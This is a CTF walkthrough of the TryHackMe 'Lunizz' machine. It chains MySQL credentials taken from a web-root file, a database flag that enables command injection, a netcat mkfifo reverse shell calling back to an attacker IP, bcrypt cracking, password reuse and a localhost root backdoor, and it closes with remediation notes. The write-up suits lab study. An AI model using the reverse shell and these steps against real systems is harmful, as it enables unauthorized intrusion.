# Lunizz CTF — TryHackMe (Medium)

**Techniques:** Hardcoded DB credentials, stateful RCE via a status flag +
reverse shell, fake decoy services, bcrypt hash cracking, password reuse
via Google Maps based hint, backdoor PHP service bypass

## Overview

MySQL creds come straight from a text file on the web root, and the DB
itself holds a kill switch that has to be flipped before the actual RCE
on the site fires. From there it's not root yet, just www-data, then a
maze of decoy "honeypot" scripts, a cracked bcrypt hash, a personal hint
pointing at a Google Maps location for a password, and finally a backdoor
PHP service on localhost that takes commands once you know the password.

## Recon

```bash
nmap -sC -sV -p- 10.112.142.136
```

```
22/tcp   ssh    OpenSSH 8.2p1
80/tcp   http   Apache 2.4.41
3306/tcp mysql  8.0.42
4444/tcp tcpwrapped
5000/tcp tcpwrapped
```

```bash
gobuster dir -u http://10.112.142.136 -w /usr/share/wordlists/dirb/big.txt -t 50
```

```
instructions.txt
```

That file contains the first flag, which also doubles as the MySQL
password.

## MySQL: Flipping the Run Flag

```bash
mysql -h 10.112.142.136 -uruncheck -p --ssl-verify-server-cert=0
```

```
MySQL [runornot]> select run from runcheck;
+------+
| run  |
+------+
|    0 |
+------+

MySQL [runornot]> UPDATE runcheck SET run = 1;
```

The web app on port 80 checks this flag before letting a command injection
endpoint actually execute anything. With `run` set to 1, the injection
point under `/whatever` goes live.

## Reverse Shell

```bash
nc -lvnp 4444
```

```bash
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/bash -i 2>&1|nc 192.168.133.45 4444 >/tmp/f
```

Submitted through the `/whatever` endpoint, lands a shell as `www-data`.

## Decoy Services

Poking around `/var/backups/.script` turns up two fake services meant to
waste an attacker's time:

- `ssh.py` on port 5000: fakes an OpenSSH banner and an OpenSSL error, does
  nothing else.
- `runasroot.py` on port 4444: pretends to offer a root shell after a
  "decode this password" challenge, but always ends with `FATAL ERROR`
  regardless of the answer. Dead end by design.

Not a real path forward, just noise to burn time.

## Cracking to adam

Inside `/proct/pass` there's a bcrypt example script and a leftover hash:

```bash
cat /etc/passwd | grep /bin/sh
```

```
adam:x:1000:1000::/home/adam:/bin/sh
mason:x:1001:1001::/home/mason:/bin/sh
```

```bash
hashcat -m 3200 -a 0 hash.txt /usr/share/wordlists/rockyou.txt
```

```
password: [REDACTED]   user: adam
```

```bash
su adam
```

## adam to mason: Google Maps Hint

```bash
cat /home/adam/Desktop/.archive/to_my_best_friend_adam.txt
```

```
do you remember our place
i love there it's soo calming
i will make that lights my password

https://www.google.com/maps/@...
```

The linked location is the aurora borealis ("northern lights"), which
turns out to literally be the password:

```bash
su mason
```

## User Flag

```bash
cat user.txt
```

```
thm{[REDACTED]}
```

## Privilege Escalation: Mason's Root Backdoor

```bash
curl http://127.0.0.1:8080
```

```
Mason's Root Backdoor
Please Send Request (with "password" and "cmdtype")
CMD TYPES: lsla, reboot, passwd
```

```bash
ps aux | grep 127.0.0.1
```

```
root   /bin/sh -c php -S 127.0.0.1:8080 -t /root/
```

A root-owned PHP dev server, only reachable locally, accepts commands if
you know the password. Reusing mason's password works:

```bash
curl http://127.0.0.1:8080 -X POST -d 'password=[REDACTED]&cmdtype=lsla'
```

Confirms root's home directory is listable. Then using the same password
with `su -`:

```bash
su -
```

```bash
cat /root/r00t.txt
```

```
thm{[REDACTED]}
```

## Fix It

- Don't ship credentials or app logic flags in plaintext files on the
  web root.
- A "kill switch" stored in a database the app itself can read/write
  isn't a real access control, anyone with DB access flips it.
- Weak passwords across the board (bcrypt-cracked, reused across users
  and services) made most of this chain trivial. Use unique, strong
  passwords per account.
- Don't expose a passwordless/easily-guessed admin backdoor on
  localhost, even "local only" isn't safe once you have any shell.
